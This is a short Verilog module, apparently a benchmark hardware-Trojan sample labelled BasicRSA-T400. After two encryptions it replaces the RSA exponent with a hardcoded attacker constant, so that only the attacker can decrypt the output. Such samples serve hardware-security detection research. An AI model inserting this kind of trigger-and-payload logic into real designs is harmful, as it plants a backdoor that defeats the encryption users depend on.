// BasicRSA-T400 Trojan: the same ds-clocked encryption counter as T300 (same TjEnable latch fix, see T300);
// after 2 encryptions the exponent is replaced by the attacker's constant 32'h009add0a (denial of service,
// only the attacker can decrypt).
module Trojan (input ds, reset, input [31:0] indata, inExp, tempout, output [31:0] exp_o, cyph_o);
  reg [31:0] TrojanCounter;
  wire TjEnable = (TrojanCounter != 32'h00000002);
  always @(posedge ds or posedge reset)
    if (reset) TrojanCounter <= 32'h00000000;
    else if (TjEnable) TrojanCounter <= TrojanCounter + 1;
  assign exp_o  = (TrojanCounter < 32'h00000002) ? inExp : 32'h009add0a;
  assign cyph_o = tempout;
endmodule
